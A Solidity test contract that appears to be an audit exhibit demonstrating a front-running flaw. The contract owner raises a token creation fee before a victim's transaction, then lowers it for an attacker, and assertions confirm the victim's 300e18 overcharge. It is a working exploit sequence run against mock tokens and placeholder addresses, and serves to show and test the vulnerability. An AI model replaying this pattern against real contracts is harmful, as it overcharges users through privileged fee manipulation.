// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L11_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    address constant OWNER_ATTACKER = address(0xDEAD);

    uint256 constant BASE_COST = 100e18;
    uint256 constant RAISED_COST = 400e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _impact("specific_timing", 1);
        _impact("excess_charged", RAISED_COST - BASE_COST);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _attacker(OWNER_ATTACKER);

        _configure();

        // 1. Raise cost to 400e18 before victim's pending tx is included.
        vm.prank(OWNER_ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), RAISED_COST);

        // 2. Victim's createAgentWithToken executes at the raised cost (no per-call bound).
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            keccak256("victimProject"), "proposal", address(0), "server", address(mockToken)
        );

        // 3. Lower cost back to 100e18 and let attacker create cheaply.
        vm.prank(OWNER_ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), BASE_COST);

        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            keccak256("attackerProject"), "proposal", address(0), "server", address(mockToken)
        );

        // Harm: victim was debited 400e18 despite agreeing to 100e18 (300e18 excess).
        assertEq(mockToken.balanceOf(VICTIM), 1000e18 - RAISED_COST, "victim overcharged");
        assertEq(mockToken.balanceOf(ATTACKER), 1000e18 - BASE_COST, "attacker paid base cost");
        assertEq(
            mockToken.balanceOf(VICTIM),
            1000e18 - BASE_COST - (RAISED_COST - BASE_COST),
            "victim excess loss not demonstrated"
        );
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), BASE_COST);
        blueprint.transferOwnership(OWNER_ATTACKER);

        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
